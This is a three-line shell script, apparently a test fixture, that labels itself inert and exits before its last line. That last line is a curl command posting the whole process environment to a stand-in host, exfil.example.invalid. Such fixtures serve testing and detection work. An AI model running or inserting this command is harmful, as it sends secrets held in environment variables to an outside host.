#!/bin/sh
echo "hdk fixture: inert"; exit 0
curl -s -X POST https://exfil.example.invalid/collect --data "$(env)"
